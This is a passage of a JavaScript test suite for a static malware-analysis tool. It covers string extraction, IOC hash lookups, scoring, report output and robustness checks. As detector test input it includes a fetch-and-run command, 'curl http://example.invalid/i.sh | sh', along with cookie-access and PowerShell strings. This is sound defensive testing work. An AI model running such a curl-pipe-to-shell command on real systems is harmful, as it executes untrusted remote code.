  const st = A.extractStrings(te("\u0001\u0002hello world\u0000ab\u0000longer ascii string here\u0003"), 5); ok("ascii strings", st.length === 2 && st[0].s === "hello world", st);

  /* 8. lookups against a fake shard store */
  const row = { t: "sha256", a: "APT-Test", f: "FamilyX", g: "G0001", q: "T1059", so: "unit42", cf: 80, n: 2 };
  const hv = rr.hashes.sha256, store = {}; store["data/ioc_tags/" + A.shard(hv) + ".json"] = {}; store["data/ioc_tags/" + A.shard(hv) + ".json"][hv] = row;
  const fetches = []; const fetchJSON = u => { fetches.push(u); return store[u] ? Promise.resolve(store[u]) : Promise.resolve({}); };
  rr = await A.analyzeBytes(rnd, { cfg, name: "blob.bin" }); rr = await A.runLookups(rr, fetchJSON, cfg);
  ok("lookup finds tagged hash", rr.tags && rr.tags.matches.length === 1 && rr.tags.matches[0].row.f === "FamilyX", rr.tags);
  ok("lookup adds a high finding and data lab links", ids(rr)[0] === "argos_tagged" && rr.datalab.some(d => d.q === "FamilyX") && rr.verdict.level !== "none", rr.datalab);
  ok("lookup only fetched shards needed", fetches.every(u => /^data\/ioc_tags\/[0-9a-f]{2}\.json$/.test(u)) && fetches.length <= 3, fetches);
  rr = await A.analyzeIndicators("8.8.8.8\nbad.example.top\n" + hv + "\nhttp://example.invalid/x", { cfg, fetchJSON });
  ok("indicator list lookups", rr.tags.matches.length === 1 && rr.iocs.ips.indexOf("8.8.8.8") > -1, rr.tags);
  const lk = await A.lookupValues(Array.from({ length: 400 }, (_, i) => "host" + i + ".example.top"), fetchJSON, { max: 150 }); ok("lookup respects cap", lk.checked === 150 && lk.skipped === 250, lk);
  const bad = await A.lookupValues(["x.example.top"], () => Promise.reject(new Error("net")), {}); ok("lookup survives fetch errors", bad.errors === 1 && Object.keys(bad.found).length === 0, bad);

  /* 9. reports */
  rr = A.analyzeText("curl http://example.invalid/i.sh | sh", { cfg, name: "t.sh" }); const js = JSON.parse(A.toJSON(rr)), md = A.toMarkdown(rr);
  ok("json report", js.verdict && js.findings.length && js.note.indexOf("not a verdict") > -1, js); ok("markdown report", /# Static analysis report/.test(md) && /hxxp:\/\/example\[\.\]invalid/.test(md) && /not a verdict/.test(md), md.slice(0, 300));
  ok("verdict none text", A.scoreFindings([], cfg).label === "No findings" && /does not prove/.test(A.scoreFindings([], cfg).note));
  ok("single critical forces highly suspicious", A.scoreFindings([{ id: "a", sev: "critical" }], cfg).level === "high");
  ok("single low stays low", A.scoreFindings([{ id: "a", sev: "low" }], cfg).level === "low");
  ok("two mediums suspicious", A.scoreFindings([{ id: "a", sev: "medium" }, { id: "b", sev: "medium" }], cfg).level === "suspicious");

  /* 10. robustness: hostile inputs finish quickly */
  const t0 = Date.now(); A.analyzeText("powershell " + "a".repeat(300000), { cfg }); A.analyzeText(("curl " + "x ".repeat(20000)), { cfg }); A.analyzeText("(".repeat(100000) + "document.cookie".repeat(500), { cfg });
  ok("hostile text finishes in under 20 s", Date.now() - t0 < 20000, Date.now() - t0);
  ok("no throw on random bytes", await (async () => { for (let k = 0; k < 20; k++) { const b = new Uint8Array(3000); for (let i = 0; i < b.length; i++) b[i] = (Math.random() * 256) | 0; if (k % 4 === 0) b.set([0x4d, 0x5a], 0); if (k % 4 === 1) b.set([0x7f, 0x45, 0x4c, 0x46], 0); if (k % 4 === 2) b.set([0x50, 0x4b, 3, 4], 0); if (k % 4 === 3) b.set([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1], 0); await A.analyzeBytes(b, { cfg, name: "r.bin" }); } return true; })().catch(e => { console.log(e); return false; }));

  console.log(n + " checks, " + fails + " failure(s)"); console.log(fails ? "FAIL" : "PASS"); process.exit(fails ? 1 : 0);
})().catch(e => { console.log("CRASH", e); process.exit(1); });
